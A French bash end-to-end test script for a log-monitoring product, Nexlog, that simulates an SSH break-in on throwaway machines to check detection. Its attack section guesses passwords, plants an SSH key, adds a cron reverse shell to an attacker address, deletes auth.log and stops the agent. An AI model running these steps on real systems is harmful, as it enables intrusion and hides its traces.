#!/bin/bash
# Essai complet sous Linux, sur deux machines jetables : installation par les vrais
# scripts, journée ordinaire, attaque par SSH, coupures, mise à jour, sauvegarde,
# désinstallation. Ne pas lancer sur de vraies machines : il y crée des comptes et
# efface des journaux.
#
#   DANS=…/dans.sh IP_SERVEUR=… IP_POSTE=… IP_BUREAU=… IP_PIRATE=… essai-linux.sh ARCHIVE
#
# ARCHIVE peut aussi être l'adresse https d'installer.sh : l'essai installe alors la
# version publiée, comme le ferait un utilisateur.
# DANS NOM COMMANDE lance une commande dans la machine « serveur » ou « poste ».
# IP_BUREAU et IP_PIRATE sont deux adresses de la machine qui lance cet essai.
set -u
ARCHIVE="$1"
URL="https://$IP_SERVEUR"
MDP='tournesol granit violon 42'
T="$(mktemp -d)"
ECHECS=()
trap 'rm -rf "$T"' EXIT

dire() { printf '%s\n' "$*"; }
verifier() { # verifier NOM CONDITION…
    local nom="$1"
    shift
    if "$@"; then dire "[OK] $nom"; else
        dire "[!!] $nom"
        ECHECS+=("$nom")
    fi
}
dans() { "$DANS" "$@"; }
api() { # api METHODE CHEMIN [JSON]
    curl -sk -m 20 -X "$1" -b "$T/pots" -c "$T/pots" -H 'x-nexlog: 1' -H 'content-type: application/json' ${3:+--data-binary "$3"} "$URL$2"
}
lire() { jq -r "$1" 2>/dev/null; }
attendre() { # attendre SECONDES COMMANDE… : jusqu'à ce qu'elle réussisse
    local fin=$((SECONDS + $1))
    shift
    until "$@"; do
        [ $SECONDS -ge $fin ] && return 1
        sleep 1
    done
}
ssh_comme() { # ssh_comme ADRESSE_SOURCE COMPTE MOT_DE_PASSE COMMANDE
    sshpass -p "$3" ssh -n -b "$1" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=10 \
        -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 "$2@$IP_POSTE" "$4" 2>&1
}
# OpenSSH récent écarte quelques secondes une adresse qui échoue : insister.
essayer() {
    local r
    for _ in 1 2 3 4 5 6 7 8 9 10; do
        r="$(ssh_comme "$@")" && { printf '%s' "$r"; return 0; }
        case "$r" in *"Permission denied"*) return 1 ;; esac
        sleep 5
    done
    return 1
}
a_traiter() { api GET '/api/alertes?vue=a_traiter' | lire '.alertes | length'; }
regles_de() { api GET "/api/alertes/$1" | lire '[.signaux[].regle] | unique | join(" ")'; }
machine() { api GET /api/machines | lire ".machines[] | select(.nom==\"$1\") | .$2"; }
actifs() { dans "$1" "systemctl is-active $2" | sort -u | grep -qx active; }

dire "── Installation du serveur"
if [[ "$ARCHIVE" == https://* ]]; then
    INSTALLER="curl -fsSL $ARCHIVE | sh -s --"
else
    INSTALLER=/root/essai/nexlog/installer.sh
    dans serveur "rm -rf /root/essai && mkdir -p /root/essai"
    dans serveur "base64 -d > /root/essai/nexlog.tar.gz" < <(base64 "$ARCHIVE")
    dans serveur "cd /root/essai && tar -xzf nexlog.tar.gz"
fi
dans serveur "$INSTALLER" | tee "$T/installation.txt" | sed 's/^/   /'
verifier "serveur et agent local en marche" actifs serveur "nexlog-serveur nexlog-agent"
CODE="$(grep -oE '[A-Z0-9]{6}-[A-Z0-9]{6}' "$T/installation.txt" | tail -n 1)"
verifier "code de première connexion affiché" test -n "$CODE"
verifier "le port 80 renvoie vers https" bash -c "curl -s -o /dev/null -w '%{redirect_url}' http://$IP_SERVEUR/ | grep -q '^https://'"
api POST /api/initialiser "{\"code\":\"$CODE\",\"entreprise\":\"Essai Linux\",\"horaires\":{\"debut\":\"00:00\",\"fin\":\"23:59\",\"jours\":[0,1,2,3,4,5,6]},\"nom\":\"Essai\",\"identifiant\":\"essai\",\"mot_de_passe\":\"$MDP\"}" >/dev/null
api POST /api/connexion "{\"identifiant\":\"essai\",\"mot_de_passe\":\"$MDP\"}" >/dev/null
verifier "connexion à l'interface" test "$(api GET /api/moi | lire .identifiant)" = essai

dire "── Ajout d'une machine avec la commande de l'interface"
COMMANDE="$(api POST /api/jetons '{"heures":1,"machines":1}' | lire .linux)"
dans poste "$COMMANDE" | sed 's/^/   /'
verifier "agent en marche" actifs poste nexlog-agent
verifier "machine surveillée" attendre 20 bash -c "[ \"\$(curl -sk -b '$T/pots' $URL/api/machines | jq '[.machines[]|select(.etat==\"active\")]|length')\" = 2 ]"
dans poste "$COMMANDE" >"$T/rejeu.txt" 2>&1
verifier "un jeton ne sert qu'une fois" grep -q 'déjà utilisé' "$T/rejeu.txt"
verifier "l'agent en place n'en souffre pas" actifs poste nexlog-agent
dans poste "nexlog-agent verifier" | sed 's/^/   /'

dire "── Journée ordinaire"
# L'administrateur prévient Nexlog avant de préparer la machine.
POSTE="$(dans poste hostname)"
ID="$(machine "$POSTE" id)"
api POST /api/interventions "{\"machine\":$ID,\"heures\":1,\"motif\":\"Préparation du poste\"}" >/dev/null
dans poste "useradd -m -s /bin/bash marie; echo 'marie:printemps2026' | chpasswd; usermod -aG sudo marie; printf 'PasswordAuthentication yes\n' > /etc/ssh/sshd_config.d/50-essai.conf; systemctl reload ssh 2>/dev/null || systemctl restart ssh"
essayer "$IP_BUREAU" marie printemp2026 true
verifier "connexion normale depuis l'entreprise" essayer "$IP_BUREAU" marie printemps2026 "echo printemps2026 | sudo -S -p '' systemctl restart cron"
essayer "$IP_BUREAU" marie printemps2026 "echo printemps2026 | sudo -S -p '' cat /etc/hosts; df -h; uptime" >/dev/null
sleep 8
api GET /api/ecartes | jq -r '.ecartes[]? | "   écarté : \(.regle) \(.titre) (\(.motif))"'
verifier "aucune question pour l'activité ordinaire" test "$(a_traiter)" = 0
E="$(api GET /api/exceptions | lire '[.exceptions[]|select(.genre=="intervention")][0].id')"
api DELETE "/api/exceptions/$E" >/dev/null

dire "── Attaque depuis Internet"
DEBUT=$SECONDS
for x in root:123456 admin:admin test:test marie:marie marie:azerty marie:marie2025 marie:Marie123 marie:soleil; do essayer "$IP_PIRATE" "${x%%:*}" "${x#*:}" true; done
S="echo printemps2026 | sudo -S -p ''"
verifier "le pirate entre avec le mot de passe deviné" essayer "$IP_PIRATE" marie printemps2026 "id >/dev/null"
essayer "$IP_PIRATE" marie printemps2026 "$S useradd -m -s /bin/bash -G sudo support2
$S sh -c 'mkdir -p /root/.ssh; echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYyTT0iPxmuT5q1mJ8Q4o0m1mVYxkOJ3JkJ0fS3cQ9p pirate@kali >> /root/.ssh/authorized_keys'
$S sh -c 'echo \"*/5 * * * * root bash -i >& /dev/tcp/$IP_PIRATE/4444 0>&1\" > /etc/cron.d/maj'
$S rm -f /var/log/auth.log
sleep 1
$S systemctl stop nexlog-agent" >/dev/null
rouge() { [ "$(api GET '/api/alertes?vue=a_traiter' | lire '[.alertes[]|select(.niveau==2)]|length')" -ge 1 ]; }
verifier "alerte urgente" attendre 20 rouge
dire "   $((SECONDS - DEBUT)) s depuis le premier essai de mot de passe"
sleep 3
api GET '/api/alertes?vue=a_traiter' | jq -r '.alertes[] | "   n° \(.id) \(.score)/100 \(.titre) (\(.regle))"'
A="$(api GET '/api/alertes?vue=a_traiter' | lire '[.alertes[]|select(.niveau==2)][0].id')"
REGLES="$(regles_de "$A")"
dire "   $REGLES"
for r in NX-CON-03 NX-CPT-01 NX-CPT-02 NX-CPT-04 NX-DRO-04 NX-SYS-01 NX-PRO-01; do verifier "étape reconnue : $r" grep -q "$r" <<<"$REGLES"; done
verifier "une seule alerte pour toute l'attaque" test "$(a_traiter)" = 1
verifier "machine signalée arrêtée" test "$(machine "$POSTE" etat)" = arretee

dire "── Coupures"
dans poste "logger -p auth.info -t sudo 'marie : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/touch pendant-arret-agent'"
dans poste "systemctl start nexlog-agent"
dans serveur "systemctl stop nexlog-serveur"
dans poste "logger -p auth.info -t sudo 'marie : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/touch pendant-arret-serveur'"
sleep 6
dans serveur "systemctl start nexlog-serveur"
une_fois() { [ "$(api GET "/api/journaux?texte=$1" | lire '.evenements | length')" = 1 ]; }
verifier "événement survenu pendant l'arrêt de l'agent, reçu une seule fois" attendre 90 une_fois pendant-arret-agent
verifier "événement survenu pendant l'arrêt du serveur, reçu une seule fois" attendre 90 une_fois pendant-arret-serveur

dire "── Mise à jour"
dans serveur "$INSTALLER" >"$T/maj.txt" 2>&1
verifier "serveur mis à jour, données conservées" test "$(api GET /api/moi | lire .identifiant)" = essai
MAJ="$(sed 's/ -- .*/ -- --mettre-a-jour/' <<<"$COMMANDE")"
dans poste "$MAJ" | sed 's/^/   /'
verifier "agent mis à jour sans nouveau jeton" actifs poste nexlog-agent
sleep 5
verifier "aucune alerte née de la mise à jour" test "$(a_traiter)" = 1

dire "── Sauvegarde et restauration"
dans serveur "systemctl stop nexlog-serveur; tar -czf /root/sauvegarde.tar.gz /var/lib/nexlog /etc/nexlog; rm -rf /var/lib/nexlog /etc/nexlog; tar -xzf /root/sauvegarde.tar.gz -C /; systemctl start nexlog-serveur" 2>/dev/null
verifier "serveur restauré" test "$(api GET /api/moi | lire .identifiant)" = essai
revenu() { [ "$(machine "$POSTE" etat)" = active ]; }
verifier "l'agent retrouve le serveur" attendre 90 revenu
verifier "archives et règles valides" dans serveur "nexlog-serveur regles >/dev/null && nexlog-serveur archives >/dev/null"

dire "── Consommation"
for m in "serveur nexlog-serveur" "serveur nexlog-agent" "poste nexlog-agent"; do
    set -- $m
    dans "$1" "awk -v n='$1 $2' '/VmRSS|RssAnon/ {printf \"   %s %s %.1f Mo\\n\", n, \$1, \$2/1024}' /proc/\$(pidof $2)/status; systemctl show $2 -p CPUUsageNSec | awk -F= -v n='$1 $2' '{printf \"   %s processeur : %.2f s\\n\", n, \$2/1e9}'"
done
dans serveur "systemd-analyze security nexlog-serveur nexlog-agent --no-pager 2>/dev/null | tail -n 2 | sed 's/^/   /'"

dire "── Journaux des services"
dans serveur "journalctl -u nexlog-serveur -u nexlog-agent -p warning --no-pager -o cat | tail -n 12 | sed 's/^/   /'"
dans poste "journalctl -u nexlog-agent -p warning --no-pager -o cat | tail -n 12 | sed 's/^/   /'"

dire "── Désinstallation"
dans poste "$(sed 's/ -- .*/ -- --desinstaller/' <<<"$COMMANDE")" | sed 's/^/   /'
dans serveur "$INSTALLER --desinstaller" | sed 's/^/   /'
vide() { dans "$1" "ls -d /usr/local/bin/nexlog* /etc/systemd/system/nexlog* /usr/share/nexlog /var/lib/nexlog-agent 2>/dev/null; id nexlog-agent 2>/dev/null; pgrep nexlog" | grep -q . && return 1 || return 0; }
verifier "rien ne reste sur le poste" vide poste
verifier "rien ne tourne sur le serveur" vide serveur
verifier "les données du serveur sont conservées" dans serveur "test -f /var/lib/nexlog/nexlog.db"

if [ ${#ECHECS[@]} -gt 0 ]; then
    dire "ÉCHECS : ${#ECHECS[@]}"
    printf '  - %s\n' "${ECHECS[@]}"
    exit 1
fi
dire "Tout est en ordre."
